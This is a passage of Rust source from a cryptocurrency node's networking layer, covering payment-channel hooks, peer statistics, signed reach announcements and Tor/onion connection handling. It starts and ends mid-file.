    /// lock, with its live connection id and the connection's [`ChannelLink`].
    /// Returns frames to send it. The default does nothing.
    fn on_peer_connected(&self, _peer: u64, _link: &ChannelLink) -> Vec<Vec<u8>> {
        Vec::new()
    }

    /// Called once a channel-capable peer's connection is gone, off the chain
    /// lock. The default does nothing.
    fn on_peer_disconnected(&self, _peer: u64) {}

    /// Called at each peer maintenance round, off the chain lock, for work
    /// that waits on time rather than on a message. The default does nothing.
    fn tick(&self) {}

    /// Called, off the chain lock and before the blocks that replace them,
    /// with the ids of every transaction a reorganization disconnected, so a
    /// spend the component reacted to and that left the chain can be forgotten
    /// and a different one classified afresh. The default does nothing.
    fn on_disconnected_txids(&self, _txids: &[Hash256]) {}

    /// Called once at startup, off the chain lock, with the chain height, the
    /// transactions of the active chain's block at a height, and the depth
    /// oracle, so the component can catch up with what confirmed while the
    /// node was down. The default does nothing.
    fn rescan(
        &self,
        _tip: u64,
        _txs_at: &dyn Fn(u64) -> Option<Vec<crate::tx::Transaction>>,
        _depth_of: &dyn Fn(&crate::tx::OutPoint) -> Option<(u64, crate::tx::TxOut)>,
    ) {
    }
}

/// The result of handing a channel message to the [`ChannelSink`].
#[derive(Default)]
pub struct ChannelOutcome {
    /// Opaque channel-message payloads to send back to the same peer.
    pub replies: Vec<Vec<u8>>,
    /// Misconduct points for a malformed or unsolicited message; zero is none.
    pub penalize: u32,
}

/// A connected peer, as the RPC `getpeers` reports it.
#[derive(Clone, Debug)]
pub struct PeerInfo {
    /// The stable connection id, the one `channelopen`/`send_channel` take.
    pub id: u64,
    /// The peer's address (or, behind a proxy, the label it is filed under).
    pub address: String,
    /// True if this node dialed the peer.
    pub outbound: bool,
    /// True once `Version` then `VerAck` have both been exchanged.
    pub handshake_complete: bool,
    /// True if the peer advertised the payment-channel capability.
    pub supports_channels: bool,
    /// The height the peer announced at the handshake.
    pub height: u64,
    /// The protocol version the peer announced (0 before its `Version`).
    pub version: u32,
    /// Whether that version follows the policy activation of this network
    /// ([`follows_activation`]): a peer that does not stops at the first
    /// block carrying a policy.
    pub follows_activation: bool,
}

#[derive(Clone)]
pub struct Node {
    shared: Arc<Mutex<Shared>>,
    magic: [u8; 4],
    next_id: Arc<AtomicU64>,
    stop: Arc<AtomicBool>,
    /// Observation counters, useful for tests and operations.
    pub stats: Arc<Stats>,
    /// SOCKS5 proxy (Tor) through which every outgoing connection goes.
    /// `None`: direct connections. See [`Node::set_proxy`].
    proxy: Arc<std::sync::RwLock<Option<SocketAddr>>>,
    /// This node's own onion service, announced to protocol-4 peers.
    own_onion: Arc<std::sync::RwLock<Option<crate::wire::OnionAddr>>>,
    /// The last result of the check of that service, an [`OnionCheck`]
    /// code. Written only by this node's own onion check.
    own_onion_check: Arc<std::sync::atomic::AtomicU8>,
    /// The wallet identity that signs this node's own reach announcement,
    /// when a wallet runs here; and when it last did.
    reach_signer: Arc<std::sync::RwLock<Option<ReachSigner>>>,
    reach_announced: Arc<Mutex<Option<Instant>>>,
    /// The labels of the bootstrap addresses the operator configured. Only a
    /// link to one of them can make a later link to the same node redundant:
    /// see the `Version` arm.
    configured: Arc<std::sync::RwLock<HashSet<SocketAddr>>>,
    /// The bootstrap addresses dialed in the clear, as resolved: with
    /// `configured`, the entry points whose refusal is recorded (see
    /// [`Node::note_entry_point`]).
    entry_points: Arc<std::sync::RwLock<HashSet<SocketAddr>>>,
    /// The payment-channel component, when this node runs channels (regtest,
    /// testnet).
    /// Its presence is what makes the node advertise the channel capability and
    /// accept channel messages; without it, channel frames are never sent and a
    /// received one is ignored.
    channel_sink: Arc<std::sync::RwLock<Option<Arc<dyn ChannelSink>>>>,
    /// The peers warned about as predating the policy activation: see
    /// [`Node::warn_peers_predating_activation`].
    activation_warned: Arc<Mutex<Warned>>,
    /// The same for the height of `Forfeit`: see
    /// [`Node::warn_peers_predating_forfeit`].
    forfeit_warned: Arc<Mutex<Warned>>,
    /// The seals of the sealed channels: see [`Node::keep_seals`].
    seals: Arc<seals::Service>,
}

/// What was logged about the peers that predate the height of one rule.
#[derive(Default)]
struct Warned {
    /// The links already named.
    links: HashSet<u64>,
    /// When the last line was logged: see [`ACTIVATION_WARNING_INTERVAL`].
    at: Option<Instant>,
}

#[derive(Default, Debug)]
pub struct Stats {
    /// The disconnect reports and their allowance: see [`report_drop`].
    drop_log: Mutex<DropLog>,
    /// Peers let go, by reason: see [`DropReason`].
    pub drops_silent: AtomicU64,
    pub drops_handshake: AtomicU64,
    pub drops_withholding: AtomicU64,
    pub drops_misconduct: AtomicU64,
    pub drops_slow_frame: AtomicU64,
    pub blocks_received: AtomicU64,
    pub blocks_accepted: AtomicU64,
    pub txs_received: AtomicU64,
    pub compacts_received: AtomicU64,
    /// Compact blocks reconstructed without any round trip.
    pub compacts_without_round_trip: AtomicU64,
    /// Compact announcements for which a reconstruction was started — mempool
    /// scan and allocation, under the lock. This is the expense the bucket
    /// bounds; see [`CMPCT_RATE_PER_SEC`].
    pub compacts_reconstructed: AtomicU64,
    /// Requested compact blocks that arrived before their parent, and waited.
    pub compacts_parked: AtomicU64,
    /// Of those, the ones resumed once their parent was connected.
    pub compacts_resumed: AtomicU64,
    /// Compact announcements rejected by the bucket, without reconstruction.
    pub compacts_rejected: AtomicU64,
    /// Compact announcements whose header was rejected **before** any
    /// reconstruction: wrong height, difficulty, timestamp or work. Nothing
    /// was searched or allocated for them; see [`Chain::check_header`].
    pub compacts_header_rejected: AtomicU64,
    pub peers_banned: AtomicU64,
    /// Inbound peers let go to make room for a newcomer; see
    /// [`eviction_candidate`].
    pub inbound_evicted: AtomicU64,
    /// `getdata` requests cut short by the peer's byte budget; see
    /// [`GETDATA_BUCKET_MAX`].
    pub getdata_throttled: AtomicU64,
    /// Blocks forking below the finality depth left aside while catching up:
    /// from a peer that dialed us, or past [`DEEP_FORK_BUDGET`].
    pub deep_forks_ignored: AtomicU64,
    /// Blocks whose parent was unknown at the time they arrived.
    ///
    /// Must stay close to zero: strict header-based synchronization only
    /// requests a body after it connects. A counter that runs away signals a
    /// resynchronization loop — exactly the defect that only shows up when
    /// running real processes.
    pub orphan_blocks: AtomicU64,
    /// Blocks rejected by validation.
    pub invalid_blocks: AtomicU64,
    /// `addr` frames part of which was ignored, for lack of the peer's budget.
    pub addresses_ignored: AtomicU64,
    /// Header requests rejected by the peer's bucket, without serving anything.
    pub headers_rejected: AtomicU64,
    /// Batches of headers received without having been requested, and
    /// therefore ignored.
    pub unrequested_headers: AtomicU64,
    /// Proofs of work verified **outside** the global lock, before the block
    /// or announcement is processed. See [`Node::check_work_outside_lock`].
    pub work_outside_lock: AtomicU64,
    /// Frames dropped for a peer whose outgoing queue was full, or that could
    /// not take a reply in time. See [`crate::outbox`].
    pub outbox_dropped: AtomicU64,
    /// Requested transactions that arrived beyond the peer's budget: dropped,
    /// never penalized.
    pub solicited_over_budget: AtomicU64,
    /// Transactions announced by a peer and not requested from it, for lack
    /// of budget: they come again with the next offer.
    pub tx_requests_deferred: AtomicU64,
    /// Transactions that arrived before their parent and went in once it did.
    pub orphans_adopted: AtomicU64,
    /// Warnings logged about a connected peer that predates the policy
    /// activation. See [`Node::warn_peers_predating_activation`].
    pub peers_predating_activation_warned: AtomicU64,
}

impl Stats {
    fn count_drop(&self, reason: DropReason) {
        let c = match reason {
            DropReason::Silent => &self.drops_silent,
            DropReason::Handshake => &self.drops_handshake,
            DropReason::Withholding => &self.drops_withholding,
            DropReason::Misconduct => &self.drops_misconduct,
            DropReason::SlowFrame => &self.drops_slow_frame,
        };
        c.fetch_add(1, Ordering::Relaxed);
    }
}

impl Node {
    pub fn new(network: Network, chain: Chain) -> Node {
        let nonce = {
            // Entropy source without dependencies: the fine-grained clock is
            // enough to tell apart two nodes on the same machine.
            let t = SystemTime::now()
                .duration_since(UNIX_EPOCH)
                .map(|d| d.subsec_nanos() as u64 ^ d.as_secs())
                .unwrap_or(1);
            t.wrapping_mul(6_364_136_223_846_793_005).wrapping_add(1)
        };
        Node {
            shared: Arc::new(Mutex::new(Shared {
                chain,
                mempool: Mempool::new(),
                getdata_global: TokenBucket {
                    tokens: GETDATA_GLOBAL_MAX,
                    last: Instant::now(),
                },
                compact_cache: Vec::new(),
                // Loopback and private ranges only make sense on regtest,
                // where everything runs on a single machine. The testnet is a
                // public network since 0.4: accepting them there let a home
                // network address travel from book to book (0.4.7).
                book: AddrBook::new(matches!(network, Network::Regtest)),
                onions: crate::addr::OnionBook::default(),
                aliases: HashMap::new(),
                rejected: HashSet::new(),
                rejected_at: Hash256::ZERO,
                full_pool_rejected: HashMap::new(),
                orphans: crate::mempool::OrphanPool::new(),
                peers: HashMap::new(),
                network,
                nonce,
                journal: None,
                snapshot_cache: None,
                parked: Vec::new(),
                asked_again: Vec::new(),
                proven_before: HashSet::new(),
                few_since: None,
                refused: Default::default(),
                channels_active: false,
                channel_scan: Vec::new(),
                channel_unscan: Vec::new(),
                reach: HashMap::new(),
                reach_kept_at: HashMap::new(),
                reach_deferred: HashMap::new(),
                inbound_arrivals: HashMap::new(),
                entry_refusals: HashMap::new(),
                entry_backoff: HashMap::new(),
                inbound_hangups: HashMap::new(),
                addr_from_inbound: HashMap::new(),
                reach_bucket: TokenBucket {
                    tokens: REACH_BUCKET_MAX,
                    last: Instant::now(),
                },
            })),
            magic: magic_for(network),
            next_id: Arc::new(AtomicU64::new(1)),
            stop: Arc::new(AtomicBool::new(false)),
            stats: Arc::new(Stats::default()),
            proxy: Arc::new(std::sync::RwLock::new(None)),
            own_onion: Arc::new(std::sync::RwLock::new(None)),
            own_onion_check: Arc::new(std::sync::atomic::AtomicU8::new(0)),
            reach_signer: Arc::new(std::sync::RwLock::new(None)),
            reach_announced: Arc::new(Mutex::new(None)),
            configured: Arc::new(std::sync::RwLock::new(HashSet::new())),
            entry_points: Arc::new(std::sync::RwLock::new(HashSet::new())),
            channel_sink: Arc::new(std::sync::RwLock::new(None)),
            activation_warned: Arc::default(),
            forfeit_warned: Arc::default(),
            seals: Arc::default(),
        }
    }

    /// Installs the payment-channel component. From then on this node
    /// advertises the channel capability in its handshake and routes inbound
    /// channel messages to `sink`. Meant for regtest, where channels are
    /// active; the caller gates on the network.
    pub fn set_channel_sink(&self, sink: Arc<dyn ChannelSink>) {
        sink.attach(self.channel_sender());
        if let Ok(mut g) = self.channel_sink.write() {
            *g = Some(sink);
        }
        self.shared.lock().unwrap().channels_active = true;
    }

    /// Whether this node speaks the channel protocol (a sink is installed).
    pub fn channels_enabled(&self) -> bool {
        self.channel_sink
            .read()
            .map(|g| g.is_some())
            .unwrap_or(false)
    }

    /// Our user agent: with the channel capability token only where channels
    /// are enabled and `open` at our tip ([`crate::policy::reached`]). Before
    /// that, a wallet's node is not told apart from any other; and the token
    /// never carries an id: the node id is what a channel session
    /// authenticates, and a stable one in the user agent would link every
    /// address the wallet connects from, through Tor or not. The token of
    /// sealed channels comes after it, on a network that has their rule.
    fn user_agent(&self, network: Network, open: bool) -> String {
        let mut agent = user_agent_base();
        if open && self.channels_enabled() {
            agent.push_str(crate::wire::CHANNELS_CAPABILITY);
            agent.push_str(crate::wire::SPLICE_CAPABILITY);
            let sink = self.channel_sink();
            let rule = crate::forfeit::may_appear_on(network);
            if rule && sink.is_some_and(|s| s.offers_seals()) {
                agent.push_str(crate::wire::SEAL_CAPABILITY);
            }
        }
        agent
    }

    /// Sends a channel message to `peer`, but only if that peer advertised the
    /// channel capability. Returns false if the peer is unknown or did not
    /// advertise it — so a node that does not speak the protocol is never sent
    /// one.
    ///
    /// Nor is one sent before channels open on this network
    /// ([`crate::policy::reached`]): a peer that predates them reads it as
    /// malformed.
    pub fn send_channel(&self, peer: u64, payload: Vec<u8>) -> bool {
        self.channel_sender().send(peer, payload)
    }

    /// A [`ChannelSender`] for this node.
    pub fn channel_sender(&self) -> ChannelSender {
        ChannelSender {
            shared: Arc::downgrade(&self.shared),
            magic: self.magic,
            stats: self.stats.clone(),
        }
    }

    /// The installed channel component, if any.
    fn channel_sink(&self) -> Option<Arc<dyn ChannelSink>> {
        self.channel_sink
            .read()
            .ok()
            .and_then(|g| g.as_ref().cloned())
    }

    /// Drains the transactions of blocks connected since the last call and
    /// hands them to the channel watcher, off the chain lock. Called after
    /// handling a message and usable by a startup rescan.
    pub fn scan_connected_blocks_for_channels(&self) {
        let sink = self.channel_sink();
        // No channel manager, nothing queued: the queues fill only once one is
        // installed (`channels_active`). Called after every message handled,
        // so the global lock is not taken for nothing.
        let Some(sink) = sink else {
            return;
        };
        let (untxs, txs) = {
            let mut g = self.shared.lock().unwrap();
            (
                std::mem::take(&mut g.channel_unscan),
                std::mem::take(&mut g.channel_scan),
            )
        };
        if !untxs.is_empty() {
            sink.on_disconnected_txids(&untxs);
        }
        // Block by block, each at its own height: a commitment's height
        // starts its to-self delay and the penalty's deadline.
        for (height, txs) in txs {
            self.drive_channels(&sink, &txs, height);
        }
    }

    /// Queues a locally connected block's transactions for the channel scan.
    /// A block received from a peer is queued inside `integrate`; one this node
    /// mines connects on another path, so the miner announces it here too, or
    /// its own channels would never see their funding confirm.
    pub fn note_local_block_for_channels(&self, b: &Block) {
        let mut g = self.shared.lock().unwrap();
        if g.channels_active {
            let height = g.chain.height();
            g.channel_scan.push((height, b.transactions.clone()));
        }
    }

    /// Drives the channel component once against the current chain state with no
    /// newly connected block — used at startup, so a funding that was already
    /// buried while the node was down is confirmed and its channel opens.
    pub fn rescan_channels(&self) {
        let sink = self
            .channel_sink
            .read()
            .ok()
            .and_then(|g| g.as_ref().cloned());
        if let Some(sink) = sink {
            // First what confirmed while the node was down: a spend of a
            // funding output it never saw is replayed block by block.
            let (tip, catching_up) = self.chain_status();
            sink.note_chain(tip, catching_up);
            let txs_at = |h: u64| {
                let g = self.shared.lock().unwrap();
                g.chain.block_at(h).map(|b| b.transactions)
            };
            let depth_of = |op: &crate::tx::OutPoint| {
                let g = self.shared.lock().unwrap();
                g.chain
                    .utxo
                    .get(op)
                    .map(|e| (tip.saturating_sub(e.height).saturating_add(1), e.output))
            };
            sink.rescan(tip, &txs_at, &depth_of);
            self.drive_channels(&sink, &[], tip);
        }
    }

    /// The chain's tip height, and whether the node is still catching up:
    /// its tip older than [`crate::chain::RECENT_TIP_SECS`] by our clock, or
    /// below the last anchor of its network — a single fresh block handed to
    /// a node restored at genesis makes its tip recent, not its chain
    /// (campaign 14, B5-2). Never on regtest, whose test chains are dated in
    /// the past (as the finality hold does; R2-1).
    fn chain_status(&self) -> (u64, bool) {
        let g = self.shared.lock().unwrap();
        let tip = g.chain.height();
        let behind = g.network != crate::address::Network::Regtest
            && (unix_now().saturating_sub(g.chain.tip().time) > crate::chain::RECENT_TIP_SECS
                || tip < crate::validate::last_anchor_height(g.network));
        (tip, behind)
    }

    /// Hands a connected block (or nothing, at startup) to the channel
    /// component with the chain height and a depth oracle, then sends the frames
    /// it returns. Off the chain lock, so the component may sign and broadcast.
    fn drive_channels(
        &self,
        sink: &Arc<dyn ChannelSink>,
        txs: &[crate::tx::Transaction],
        height: u64,
    ) {
        // Depths are read at the current tip, whatever block is being handed;
        // the component is told that tip first, and whether it is recent.
        let (tip, catching_up) = self.chain_status();
        sink.note_chain(tip, catching_up);
        let depth_of = |op: &crate::tx::OutPoint| {
            let g = self.shared.lock().unwrap();
            g.chain
                .utxo
                .get(op)
                .map(|e| (tip.saturating_sub(e.height).saturating_add(1), e.output))
        };
        let frames = sink.on_connected_block(txs, height, &depth_of);
        for (peer, frame) in frames {
            self.send_channel(peer, frame);
        }
        let find = |hash: &crate::hash::Hash256| {
            let g = self.shared.lock().unwrap();
            g.chain
                .utxo
                .spendable_for(hash, tip, g.network)
                .into_iter()
                .map(|(o, e)| (o, e.output))
                .collect::<Vec<_>>()
        };
        sink.recover_key_outputs(tip, &find);
    }

    /// A stable, sorted view of every connected peer, for the RPC. The `id` is
    /// the one [`Node::send_channel`] and `channelopen` take: it is fixed for
    /// the life of the connection, so a caller can read it here and name it.
    pub fn peer_list(&self) -> Vec<PeerInfo> {
        let g = self.shared.lock().unwrap();
        let mut v: Vec<PeerInfo> = g
            .peers
            .iter()
            .map(|(id, p)| PeerInfo {
                id: *id,
                address: p.addr.to_string(),
                outbound: p.outbound,
                handshake_complete: p.handshaked,
                supports_channels: p.channels,
                height: p.start_height,
                version: p.version,
                follows_activation: follows_activation(g.network, p.version),
            })
            .collect();
        v.sort_by_key(|p| p.id);
        v
    }

    /// The peers channel frames may go to (see [`channel_link`]), by id.
    pub fn channel_peers(&self) -> Vec<u64> {
        let g = self.shared.lock().unwrap();
        g.peers
            .iter()
            .filter(|(_, p)| p.handshaked && channel_link(g.network, p))
            .map(|(id, _)| *id)
            .collect()
    }

    /// Records the bootstrap addresses the operator configured, by the
    /// label their links are filed under (see `socks::Target::label`).
    pub fn set_configured_targets(&self, labels: Vec<SocketAddr>) {
        if let Ok(mut g) = self.configured.write() {
            *g = labels.into_iter().collect();
        }
    }

    /// Records `addr` as an entry point: a bootstrap address, as resolved,
    /// about to be dialed in the clear. Only an entry point's refusal is
    /// recorded and shown: any address learned from gossip, once dialed,
    /// could otherwise make this node say for ten minutes that an entry
    /// point turned it away. At most [`MAX_ENTRY_POINTS`] are kept: when
    /// full, they are forgotten and the latest resolutions start afresh,
    /// rather than the entry points of a long run going unrecorded.
    pub fn note_entry_point(&self, addr: SocketAddr) {
        if let Ok(mut g) = self.entry_points.write() {
            if g.len() >= MAX_ENTRY_POINTS && !g.contains(&addr) {
                g.clear();
            }
            g.insert(addr);
        }
    }

    /// Whether `addr` is an entry point: dialed in the clear as one (see
    /// [`Node::note_entry_point`]), or, through Tor, the label of a
    /// bootstrap address the operator configured.
    fn is_entry_point(&self, addr: SocketAddr) -> bool {
        let known = |set: &std::sync::RwLock<HashSet<SocketAddr>>| {
            set.read().map(|g| g.contains(&addr)).unwrap_or(false)
        };
        known(&self.entry_points) || known(&self.configured)
    }

    /// Declares this node's own onion service, announced to every
    /// protocol-4 peer at the handshake and in replies to `getaddr`.
    pub fn set_own_onion(&self, a: Option<crate::wire::OnionAddr>) {
        if let Ok(mut g) = self.own_onion.write() {
            *g = a;
        }
    }

    // --- Reaching name owners --------------------------------------------

    /// Installs the wallet identity that signs this node's reach
    /// announcement.
    pub fn set_reach_signer(&self, signer: ReachSigner) {
        if let Ok(mut g) = self.reach_signer.write() {
            *g = Some(signer);
        }
    }

    /// Checks a reach announcement and keeps it if it is genuine, fresher
    /// than the one known, and its key owns a name on this node's chain;
    /// relays it then to every other peer that speaks protocol 6. `from` is
    /// the peer it came from, `None` for this node's own.
    pub fn accept_reach(&self, r: crate::wire::Reach, from: Option<u64>) -> ReachVerdict {
        // An address is announced only if public: one on the loopback or a
        // local network made every wallet that called the owner dial into
        // its own machine (red-team campaign 15). Without blame: a node of
        // an earlier version relays such an announcement.
        if let crate::wire::ReachTarget::Ipv4 { ip, port } = &r.target {
            if !crate::addr::public_endpoint(*ip, *port) {
                return ReachVerdict::Ignored;
            }
        }
        let owner = crate::sig::pubkey_hash(crate::sig::SchemeId::MlDsa87, &r.pubkey);
        let now = unix_now();
        if r.time > now.saturating_add(REACH_MAX_SKEW) || r.time.saturating_add(REACH_MAX_AGE) < now
        {
            return ReachVerdict::Ignored;
        }
        let network = {
            let g = self.shared.lock().unwrap();
            if g.chain.utxo.names().owned(&owner) == 0 {
                return ReachVerdict::Ignored;
            }
            if g.reach.get(&owner).is_some_and(|k| k.time >= r.time) {
                return ReachVerdict::Ignored;
            }
            // Too soon, and no newer than the one already waiting: nothing
            // to verify.
            if from.is_some()
                && reach_too_soon(&g, &owner, &r, now)
                && g.reach_deferred
                    .get(&owner)
                    .is_some_and(|d| d.time >= r.time)
            {
                return ReachVerdict::Ignored;
            }
            g.network
        };
        let message = crate::names::reach_message(network, &r.pubkey, &r.target, r.time);
        match crate::sig::verify(
            crate::sig::SchemeId::MlDsa87,
            &r.pubkey,
            &message,
            &r.signature,
        ) {
            Ok(()) => {}
            // This build cannot verify: nobody lied, nothing is kept.
            Err(crate::sig::VerifyError::SchemeUnavailable(_)) => return ReachVerdict::Ignored,
            Err(_) => return ReachVerdict::Forged,
        }
        let targets: Vec<Arc<Outbox>> = {
            let mut g = self.shared.lock().unwrap();
            // Checked again: another peer's copy may have been kept while
            // this one was being verified.
            if g.reach.get(&owner).is_some_and(|k| k.time >= r.time) {
                return ReachVerdict::Ignored;
            }
            // Genuine but too soon: held back rather than dropped, so that a
            // copy kept a moment earlier — a stale one replayed first, or the
            // owner's own previous one — does not hold the current one back
            // until its next announcement, six hours later.
            if from.is_some() && reach_too_soon(&g, &owner, &r, now) {
                if g.reach_deferred
                    .get(&owner)
                    .is_some_and(|d| d.time >= r.time)
                {
                    return ReachVerdict::Ignored;
                }
                if g.reach_deferred.len() >= MAX_REACH && !g.reach_deferred.contains_key(&owner) {
                    if let Some(oldest) = g
                        .reach_deferred
                        .iter()
                        .min_by_key(|(_, d)| d.time)
                        .map(|(o, _)| *o)
                    {
                        g.reach_deferred.remove(&oldest);
                    }
                }
                g.reach_deferred.insert(owner, r);
                return ReachVerdict::Deferred;
            }
            // The relay budget, shared by all peers, is spent only on
            // genuine announcements.
            if from.is_some()
                && !g.reach_bucket.allow_with(
                    1,
                    Instant::now(),
                    REACH_BUCKET_MAX,
                    REACH_RATE_PER_SEC,
                )
            {
                return ReachVerdict::Ignored;
            }
            keep_reach(&mut g, owner, &r, now, from)
        };
        self.broadcast(&targets, &Message::Reach(Box::new(r)));
        ReachVerdict::Kept
    }

    /// Keeps and relays the announcements held back by the spacing whose
    /// time has come ([`ReachVerdict::Deferred`]): their signatures were
    /// checked on arrival. Called with the other periodic announcements.
    pub fn promote_deferred_reach(&self) {
        self.promote_deferred_reach_at(unix_now());
    }

    fn promote_deferred_reach_at(&self, now: u64) {
        let ready: Vec<(Vec<Arc<Outbox>>, crate::wire::Reach)> = {
            let mut g = self.shared.lock().unwrap();
            // At most one burst of the shared budget per round: the rest
            // waits for the next one, two minutes later.
            let due: Vec<Hash256> = g
                .reach_deferred
                .iter()
                .filter(|(o, d)| !reach_too_soon(&g, o, d, now))
                .map(|(o, _)| *o)
                .take(REACH_BUCKET_MAX as usize)
                .collect();
            let mut ready = Vec::new();
            for owner in due {
                let Some(r) = g.reach_deferred.remove(&owner) else {
                    continue;
                };
                let stale = r.time.saturating_add(REACH_MAX_AGE) < now;
                let superseded = g.reach.get(&owner).is_some_and(|k| k.time >= r.time);
                let named = g.chain.utxo.names().owned(&owner) > 0;
                if stale || superseded || !named {
                    continue;
                }
                let targets = keep_reach(&mut g, owner, &r, now, None);
                ready.push((targets, r));
            }
            ready
        };
        for (targets, r) in ready {
            self.broadcast(&targets, &Message::Reach(Box::new(r)));
        }
    }

    /// Test hook: promotes as if the clock read `now`.
    #[cfg(all(test, feature = "mldsa"))]
    pub(crate) fn promote_deferred_reach_for_tests(&self, now: u64) {
        self.promote_deferred_reach_at(now);
    }

    /// Fills the reach table with `n` stand-in owners, kept now: for the
    /// tests of a full table.
    #[cfg(all(test, feature = "mldsa"))]
    pub(crate) fn fill_reach_for_tests(&self, n: usize, template: &crate::wire::Reach) {
        let mut g = self.shared.lock().unwrap();
        let now = unix_now();
        for i in 0..n {
            let mut b = [0xeeu8; 32];
            b[..8].copy_from_slice(&(i as u64).to_le_bytes());
            g.reach.insert(Hash256(b), template.clone());
            g.reach_kept_at.insert(Hash256(b), (now, template.time));
        }
    }

    /// Where the owner `owner` said it can be reached, if this node knows.
    pub fn reach_of(&self, owner: &Hash256) -> Option<crate::wire::ReachTarget> {
        let g = self.shared.lock().unwrap();
        held_reach(&g, owner).map(|r| r.target.clone())
    }

    /// Asks every peer that speaks protocol 6 where `owner` can be reached.
    /// Returns how many were asked.
    pub fn request_reach(&self, owner: Hash256) -> usize {
        let targets: Vec<Arc<Outbox>> = {
            let g = self.shared.lock().unwrap();
            g.peers
                .values()
                .filter(|p| p.handshaked && reads_names(p.version))
                .map(|p| p.writer.clone())
                .collect()
        };
        self.broadcast(&targets, &Message::GetReach(owner));
        targets.len()
    }

    /// Dials a reach target: an onion service through the proxy, an IPv4
    /// address as any peer. Blocks for the connection only; the handshake
    /// and the channel session follow on their own.
    pub fn dial_reach(&self, target: &crate::wire::ReachTarget) -> std::io::Result<u64> {
        match target {
            crate::wire::ReachTarget::Onion { name, port } => {
                self.connect_target(&crate::socks::Target::Name(format!("{name}.onion"), *port))
            }
            crate::wire::ReachTarget::Ipv4 { ip, port } => {
                if !crate::addr::public_endpoint(*ip, *port) {
                    return Err(std::io::Error::new(
                        std::io::ErrorKind::InvalidInput,
                        "not a public address",
                    ));
                }
                self.connect(SocketAddr::from((*ip, *port)))
            }
        }
    }

    /// Announces where this node's wallet can be reached, when it can be and
    /// its identity owns a name: at most every [`REACH_REANNOUNCE`], unless
    /// `force`. Its own onion service is the only target it announces: a
    /// home wallet is reached through Tor. Returns whether it announced.
    pub fn announce_reach(&self, force: bool) -> bool {
        self.promote_deferred_reach();
        let Some(signer) = self.reach_signer.read().ok().and_then(|g| g.clone()) else {
            return false;
        };
        let Some(onion) = self.own_onion() else {
            return false;
        };
        {
            let last = self.reach_announced.lock().unwrap();
            if !force && last.is_some_and(|t| t.elapsed() < REACH_REANNOUNCE) {
                return false;
            }
        }
        let owner = crate::sig::pubkey_hash(crate::sig::SchemeId::MlDsa87, &signer.pubkey);
        let network = {
            let g = self.shared.lock().unwrap();
            if g.chain.utxo.names().owned(&owner) == 0 {
                return false;
            }
            g.network
        };
        let target = crate::wire::ReachTarget::Onion {
            name: onion.name.clone(),
            port: onion.port,
        };
        let time = unix_now();
        let message = crate::names::reach_message(network, &signer.pubkey, &target, time);
        let Ok(signature) = (signer.sign)(&message) else {
            return false;
        };
        let r = crate::wire::Reach {
            pubkey: signer.pubkey.clone(),
            target,
            time,
            signature,
        };
        let kept = self.accept_reach(r, None) == ReachVerdict::Kept;
        if kept {
            *self.reach_announced.lock().unwrap() = Some(Instant::now());
        }
        kept
    }

    fn own_onion(&self) -> Option<crate::wire::OnionAddr> {
        self.own_onion
            .read()
            .ok()
            .and_then(|g| g.clone())
            .map(|mut a| {
                a.last_seen = unix_now();
                a
            })
    }

    /// Onion names to try, at most `count`: neither already connected nor
    /// this node's own.
    pub fn onions_to_try(&self, count: usize) -> Vec<crate::wire::OnionAddr> {
        let own = self.own_onion();
        let g = self.shared.lock().unwrap();
        g.onions
            .to_try()
            .into_iter()
            .filter(|a| own.as_ref().map(|o| o.name != a.name).unwrap_or(true))
            .filter(|a| {
                let label = crate::socks::Target::Name(a.host(), a.port).label();
                let alias_of = g.aliases.get(&label).copied();
                !g.peers
                    .values()
                    .any(|p| p.addr == label || (alias_of.is_some() && p.remote_nonce == alias_of))
            })
            .take(count)
            .collect()
    }

    pub fn note_onion_result(&self, a: &crate::wire::OnionAddr, ok: bool) {
        let mut g = self.shared.lock().unwrap();
        if ok {
            g.onions.note_success(&a.name, a.port, unix_now());
        } else {
            g.onions.note_failure(&a.name, a.port, unix_now());
        }
    }

    /// The onion names known, with whether each answered: to write at
    /// shutdown.
    pub fn onion_entries(&self) -> Vec<crate::addr::OnionEntry> {
        self.shared.lock().unwrap().onions.entries()
    }

    /// Pours onion names back into the book: from `onions.dat` at startup,
    /// with the names that answered before.
    pub fn seed_onions(&self, v: Vec<(crate::wire::OnionAddr, u64)>) -> usize {
        self.seed_onion_file(
            v.into_iter()
                .map(|(a, answered)| (a, answered, crate::addr::ONION_SOURCE_LOCAL))
                .collect(),
        )
    }

    /// [`Self::seed_onions`], each name under the source that wrote it, as
    /// `onions.dat` keeps it: its share of the book is counted again.
    pub fn seed_onion_file(&self, v: Vec<(crate::wire::OnionAddr, u64, u64)>) -> usize {
        let mut g = self.shared.lock().unwrap();
        let now = unix_now();
        let before = g.onions.len();
        for (a, answered, source) in v {
            let (name, port) = (a.name.clone(), a.port);
            let label = crate::socks::Target::Name(a.host(), a.port).label();
            g.onions.add_from(a, now, source);
            if answered > 0 {
                g.proven_before.insert(label);
                g.onions.mark_answered(&name, port, answered);
            }
        }
        g.onions.len() - before
    }

    /// Number of onion names known.
    pub fn onion_count(&self) -> usize {
        self.shared.lock().unwrap().onions.len()
    }

    /// What Tor brings this node, in numbers: onion names known, established
    /// connections to onion services, and established inbound connections
    /// handed over by the local Tor (they come from the loopback). The last
    /// one is counted only when this node announces an onion service: on a
    /// machine running several nodes, loopback peers are not Tor's.
    pub fn onion_status(&self) -> OnionStatus {
        let serving = self.own_onion().is_some();
        let g = self.shared.lock().unwrap();
        let labels: HashSet<SocketAddr> = g
            .onions
            .to_announce(crate::addr::MAX_ONIONS)
            .into_iter()
            .map(|a| crate::socks::Target::Name(a.host(), a.port).label())
            .collect();
        let mut s = OnionStatus {
            serving,
            known: g.onions.len(),
            check: self.own_onion_check(),
            ..OnionStatus::default()
        };
        for p in g.peers.values().filter(|p| p.handshaked) {
            if p.outbound && labels.contains(&p.addr) {
                s.outbound += 1;
            } else if serving && !p.outbound && p.addr.ip().is_loopback() {
                s.inbound += 1;
            }
        }
        s
    }

    /// Sends every outgoing connection through the SOCKS5 proxy at `p`
    /// (Tor), from now on. There is no fallback to a direct connection: a
    /// node asked to hide its address that quietly connected in the clear
    /// when the proxy failed would betray the person who asked.
    pub fn set_proxy(&self, p: Option<SocketAddr>) {
        if let Ok(mut g) = self.proxy.write() {
            *g = p;
        }
    }

    /// The proxy in use, if any.
    pub fn proxy(&self) -> Option<SocketAddr> {
        self.proxy.read().ok().and_then(|g| *g)
    }

    /// Calls this node's own onion service through Tor and hangs up at once,
    /// as anyone who wants to reach it would: `None` when there is no onion
    /// service or no proxy to try it with. A Tor that stalled after the
    /// computer slept kept its process alive and its service unreachable for
